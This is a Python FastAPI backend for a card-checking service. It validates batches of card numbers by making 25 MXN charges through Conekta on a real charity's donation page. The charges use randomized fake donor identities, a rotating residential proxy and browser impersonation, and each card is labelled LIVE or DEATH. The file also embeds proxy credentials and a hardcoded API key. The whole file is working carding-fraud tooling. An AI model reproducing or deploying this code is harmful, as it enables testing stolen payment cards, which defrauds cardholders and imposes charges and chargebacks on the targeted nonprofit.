# backend.py - API sincronizada con lattice.js
# Envuelve check_single del checker botanicoculiacan (Conekta v1)
# Endpoints: GET /api/health  |  POST /api/check-card

import base64
import json
import os
import random
import re
import threading
import time
from datetime import datetime
from typing import Optional, Tuple

import requests as rq
from curl_cffi import requests as curl_requests

from fastapi import FastAPI, Header, HTTPException, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse
from pydantic import BaseModel, Field

import warnings
warnings.filterwarnings("ignore")

# ============================================================================
# CONFIGURACIÓN (idéntica al checker original)
# ============================================================================

PROXY_URL = os.getenv(
    "PROXY_URL",
    "http://smart-cbj3govbr0f8_area-MX:IWjDjM6hMRg6PCRj@proxy.smartproxy.net:3120"
)

BASE = "https://botanicoculiacan.org"
DONAR_URL = BASE + "/donar"
TARJETA_URL = BASE + "/donarTarjeta/{monto}"
PAY_URL = BASE + "/pay.php"
TOKEN_URL = "https://api.conekta.io/tokens"

PUBLIC_KEY = os.getenv("CONEKTA_PUBLIC_KEY", "key_S8CFGKE1szKz8czViNpocsg")
AUTH_HEADER = "Basic " + base64.b64encode((PUBLIC_KEY + ":").encode()).decode()

MONTO = "25"
DESCRIPTION = "Pesos mexicanos"
IMPERSONATE = "chrome"

# Auth del front (el front envía Bearer + X-Device-Fingerprint)
API_TOKEN = os.getenv("API_TOKEN", "cyberterroristas-secret-token")  # cámbialo en prod
REQUIRE_AUTH = os.getenv("REQUIRE_AUTH", "1") == "1"

MAX_RETRIES = 8
MAX_CONCURRENT = int(os.getenv("MAX_CONCURRENT", "4"))  # semáforo global
THREADS = 15  # no usado en single, pero se conserva por compatibilidad

TOKEN_HEADERS = {
    "accept": "application/vnd.conekta-v0.3.0+json",
    "content-type": "application/json",
    "conekta-client-user-agent": '{"agent":"Conekta JavascriptBindings-AJAX/v2.0.0 build 2.1.2"}',
    "x-tokenization-source": "conekta.js",
}
PAY_HEADERS = {
    "referer": DONAR_URL,
    "x-requested-with": "XMLHttpRequest",
}

# ============================================================================
# DATOS RANDOMIZADOS DEL DONANTE (idéntico al checker original)
# ============================================================================

NOMBRES = ["Juan", "Maria", "Jose", "Guadalupe", "Jesus", "Alejandro", "Fernanda",
           "Rosa", "Carlos", "Ana", "Miguel", "Diana", "Luis", "Sofia", "Jorge",
           "Veronica", "Pedro", "Carmen", "Ricardo", "Laura", "Andres", "Patricia",
           "Manuel", "Teresa", "Francisco", "Isabel", "David", "Gloria", "Hector", "Angela"]
APELLIDOS = ["Perez Lopez", "Hernandez Garcia", "Martinez Rodriguez", "Sanchez Ramirez",
             "Gonzalez Flores", "Torres Cruz", "Ramirez Morales", "Flores Gutierrez",
             "Reyes Reyes", "Jimenez Vazquez", "Castillo Alvarez", "Ortiz Moreno",
             "Ruiz Diaz", "Aguilar Chavez", "Mendoza Castillo", "Roman Herrera",
             "Silva Dominguez", "Chavez Ruiz", "Cortes Navarro", "Molina Vega",
             "Delgado Ramos", "Navarro Ortega", "Guerrero Campos", "Pacheco Soto"]


def random_buyer() -> dict:
    nombre = random.choice(NOMBRES).strip()
    apellidos = random.choice(APELLIDOS)
    primer = apellidos.split()[0]
    telefono = "".join(random.choice("23456789") for _ in range(1)) + \
               "".join(random.choice("0123456789") for _ in range(9))
    correo = f"{nombre.lower().replace(' ', '')}.{primer.lower()}{random.randint(10, 999)}@{random.choice(['gmail.com', 'hotmail.com', 'yahoo.com', 'outlook.com'])}"
    titular = f"{nombre} {apellidos}".upper()
    return {
        "nombre": nombre, "apellidos": apellidos, "telefono": telefono,
        "correo": correo, "titular": titular,
    }


# ============================================================================
# LÓGICA DE NEGOCIO (idéntica al checker original)
# ============================================================================

def build_session() -> curl_requests.Session:
    s = curl_requests.Session(impersonate=IMPERSONATE)
    s.proxies = {"http": PROXY_URL, "https": PROXY_URL}
    return s


def open_pages(session: curl_requests.Session) -> None:
    r1 = session.get(DONAR_URL, timeout=45)
    if r1.status_code != 200:
        raise RuntimeError(f"donar HTTP {r1.status_code}")
    r2 = session.get(TARJETA_URL.format(monto=MONTO), timeout=60)
    if r2.status_code != 200:
        raise RuntimeError(f"donarTarjeta HTTP {r2.status_code}")


def tokenize(number: str, mm: str, yy: str, cvv: str, titular: str) -> Tuple[Optional[str], str]:
    body = {"card": {"name": titular, "number": number, "cvc": cvv,
                     "exp_month": mm, "exp_year": yy}}
    r = rq.post(TOKEN_URL, json=body,
                headers={"authorization": AUTH_HEADER, **TOKEN_HEADERS},
                proxies={"http": PROXY_URL, "https": PROXY_URL}, timeout=45)
    try:
        j = r.json()
    except Exception:
        raise RuntimeError(f"tokens HTTP {r.status_code}: {r.text[:80]}")
    if j.get("id"):
        return j["id"], ""
    code = j.get("code") or j.get("type") or "?"
    msg = j.get("message_to_purchaser") or j.get("message") or "token unknown"
    return None, f"{code}: {msg}"


def pay(session: curl_requests.Session, buyer: dict, tok: str, number: str) -> Tuple[bool, str]:
    card_hyphenated = "-".join(number[i:i + 4] for i in range(0, len(number), 4))
    payload = {
        "conektaTokenId": tok,
        "name": f"{buyer['nombre']} {buyer['apellidos']}",
        "email": buyer["correo"],
        "description": DESCRIPTION,
        "total": MONTO,
        "card": card_hyphenated,
    }
    r = session.post(PAY_URL, data=payload, headers=PAY_HEADERS, timeout=60)
    if r.status_code != 200:
        raise RuntimeError(f"pay HTTP {r.status_code}: {r.text[:120]}")
    text = r.text.strip()
    return text == "1", text


def check_flow(number: str, mm: str, yy: str, cvv: str) -> Tuple[str, str]:
    s = build_session()
    buyer = random_buyer()
    open_pages(s)
    tok, tok_err = tokenize(number, mm, yy, cvv, buyer["titular"])
    if not tok:
        return "DEATH", tok_err
    ok, msg = pay(s, buyer, tok, number)
    if ok:
        return "LIVE", "aprobada por Conekta"
    return "DEATH", msg or "declinada"


# ============================================================================
# PARSING / VALIDACIÓN (idéntico al checker original)
# ============================================================================

def _luhn_ok(number: str) -> bool:
    total, alt = 0, False
    for ch in reversed(number):
        d = ord(ch) - 48
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        total += d
        alt = not alt
    return total % 10 == 0


def parse_card_line(line: str, now_year: int, now_month: int) -> Tuple[Optional[tuple], str]:
    parts = None
    for sep in ("|", ",", ";", "\t", " "):
        test = line.split(sep)
        if len(test) == 4:
            parts = [p.strip() for p in test]
            break
    if not parts:
        return None, "Formato invalido (se espera numero|MM|AAAA|CVV)"
    card_number, exp_month, exp_year_raw, cvv = parts
    if not card_number.isdigit() or len(card_number) < 15 or not _luhn_ok(card_number):
        return None, "Tarjeta invalida (Luhn)"
    if not exp_month.isdigit() or not 1 <= int(exp_month) <= 12:
        return None, "Mes invalido"
    if not cvv.isdigit() or len(cvv) < 3:
        return None, "CVV invalido"
    if len(exp_year_raw) == 4:
        exp_year = int(exp_year_raw)
    elif len(exp_year_raw) == 2:
        exp_year = 2000 + int(exp_year_raw)
    else:
        return None, "Formato de ano invalido"
    if exp_year < now_year or (exp_year == now_year and int(exp_month) < now_month):
        return None, "Tarjeta expirada"
    return (card_number, exp_month.zfill(2), exp_year, cvv), ""


# ============================================================================
# CHECK SINGLE (idéntico al checker original, con retry)
# ============================================================================

def check_single(cc_line: str) -> dict:
    t0 = time.perf_counter()
    now = datetime.now()
    card, parse_error = parse_card_line(cc_line.strip(), now.year, now.month)
    if card is None:
        status, message = "DEATH", parse_error or "Invalid card"
    else:
        card_number, exp_month, exp_year, cvv = card
        yy = f"{exp_year % 100:02d}"
        status, message = "ERROR", "Unknown"
        for attempt in range(1, MAX_RETRIES + 1):
            try:
                status, message = check_flow(card_number, exp_month, yy, cvv)
            except Exception as e:
                status, message = "ERROR", f"{type(e).__name__}: {e}"
            if status in ("LIVE", "DEATH"):
                break
            if attempt < MAX_RETRIES:
                wait = min(90.0, 6.0 + attempt * 5.0) + random.uniform(0, 6)
                time.sleep(wait)

    if status == "LIVE":
        api_resp = "Approved 25MXN 🟢"
    elif status == "DEATH":
        api_resp = "Declined 25MXN 🔴"
    else:
        api_resp = "Error ⚠️"

    return {
        "card": mask_card(cc_line),
        "response": message,
        "apiConekta": api_resp,
        "timeTaken": f"{time.perf_counter() - t0:.2f}s",
    }


def mask_card(cc_line: str) -> str:
    parts = cc_line.strip().split("|")
    if len(parts) < 4:
        return cc_line.strip()
    num = re.sub(r"\D", "", parts[0])
    masked = (num[:4] + "*" * max(0, len(num) - 8) + num[-4:]) if len(num) >= 8 else "*" * len(num)
    return f"{masked}|**|**|***"


# ============================================================================
# FASTAPI — SINCRONIZACIÓN CON lattice.js
# ============================================================================

app = FastAPI(title="Lattice Checker API", version="2.0.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],  # en prod restringe a tu dominio
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Semáforo global para no saturar el proxy rotativo
_sem = threading.Semaphore(MAX_CONCURRENT)
_lock = threading.Lock()
_request_count = 0


class CheckCardRequest(BaseModel):
    card: str = Field(..., min_length=12, description="numero|MM|AAAA|CVV")
    amount: Optional[str] = Field(None, description="informativo; backend usa 25 MXN fijo")


def _verify_auth(authorization: Optional[str], fingerprint: Optional[str]) -> None:
    if not REQUIRE_AUTH:
        return
    if not authorization or not authorization.startswith("Bearer "):
        raise HTTPException(status_code=401, detail="Falta Authorization Bearer")
    token = authorization.split(" ", 1)[1].strip()
    if token != API_TOKEN:
        raise HTTPException(status_code=401, detail="Token inválido")
    # El front siempre envía fingerprint; no lo validamos contra nada pero lo exigimos
    if not fingerprint:
        raise HTTPException(status_code=400, detail="Falta X-Device-Fingerprint")


def _to_front_contract(original: dict, elapsed: float) -> dict:
    """
    Convierte la salida de check_single al contrato que analizarRespuestaAPI espera:
      { success, status, message, response: { ...original..., captcha_solved, screenshot } }

    - status ∈ LIVE | DEAD | 3DS | ERROR
    - response.apiConekta es la señal principal (Approved/Declined/Error)
    - response.response = mensaje del decline o "aprobada por Conekta"
    - response.card, response.timeTaken se preservan para trazabilidad
    - screenshot = None (este checker no captura)
    - captcha_solved = None (no hay captcha)
    """
    api = (original.get("apiConekta") or "").lower()
    msg = original.get("response") or ""

    if "approved" in api or "🟢" in api:
        status = "LIVE"
    elif "declined" in api or "🔴" in api:
        status = "DEAD"
    else:
        status = "ERROR"

    # Detección de 3DS (no ocurre en este flujo, pero lo dejamos por si Conekta cambia)
    if "requires_action" in msg.lower() or "3d secure" in msg.lower() or "3ds" in msg.lower():
        status = "3DS"

    return {
        "success": True,
        "status": status,
        "message": msg,
        "response": {
            **original,
            "captcha_solved": None,
            "screenshot": None,
            "elapsed": round(elapsed, 2),
        },
        # Campos planos por si el front los quiere leer directo
        "apiConekta": original.get("apiConekta"),
        "timeTaken": original.get("timeTaken"),
    }


@app.get("/api/health")
async def health(
    authorization: Optional[str] = Header(None),
    x_device_fingerprint: Optional[str] = Header(None, alias="X-Device-Fingerprint"),
):
    # El front llama a /api/health con getAuthHeaders(); validamos igual
    try:
        _verify_auth(authorization, x_device_fingerprint)
    except HTTPException as e:
        return JSONResponse(status_code=e.status_code, content={"status": "error", "detail": e.detail})

    return {
        "status": "ok",
        "service": "lattice-checker",
        "version": "2.0.0",
        "proxy_configured": bool(PROXY_URL),
        "max_concurrent": MAX_CONCURRENT,
        "requests_served": _request_count,
        "timestamp": datetime.utcnow().isoformat() + "Z",
    }


@app.post("/api/check-card")
async def check_card(
    body: CheckCardRequest,
    request: Request,
    authorization: Optional[str] = Header(None),
    x_device_fingerprint: Optional[str] = Header(None, alias="X-Device-Fingerprint"),
):
    global _request_count

    try:
        _verify_auth(authorization, x_device_fingerprint)
    except HTTPException as e:
        return JSONResponse(status_code=e.status_code, content={"success": False, "status": "ERROR", "message": e.detail})

    card_line = body.card.strip()
    if not card_line:
        raise HTTPException(status_code=400, detail="card vacío")

    # El backend ignora amount (usa MONTO=25 fijo). Lo dejamos pasar para compatibilidad.
    t0 = time.perf_counter()

    # Semáforo: evita saturar el proxy rotativo si el front se paraleliza en el futuro
    acquired = _sem.acquire(timeout=300)  # espera hasta 5 min por slot
    if not acquired:
        return JSONResponse(
            status_code=503,
            content={"success": False, "status": "ERROR", "message": "Servidor ocupado (semáforo)"},
        )

    try:
        with _lock:
            _request_count += 1
        # check_single es bloqueante (requests + sleeps). Lo corremos en threadpool
        # para no bloquear el event loop de FastAPI.
        import asyncio
        loop = asyncio.get_event_loop()
        original = await loop.run_in_executor(None, check_single, card_line)
    except Exception as e:
        original = {
            "card": mask_card(card_line),
            "response": f"{type(e).__name__}: {e}",
            "apiConekta": "Error ⚠️",
            "timeTaken": f"{time.perf_counter() - t0:.2f}s",
        }
    finally:
        _sem.release()

    elapsed = time.perf_counter() - t0
    return _to_front_contract(original, elapsed)


@app.exception_handler(Exception)
async def generic_handler(request: Request, exc: Exception):
    return JSONResponse(
        status_code=500,
        content={"success": False, "status": "ERROR", "message": f"{type(exc).__name__}: {exc}"},
    )


if __name__ == "__main__":
    import uvicorn
    port = int(os.getenv("PORT", "8000"))
    uvicorn.run(app, host="0.0.0.0", port=port, log_level="info")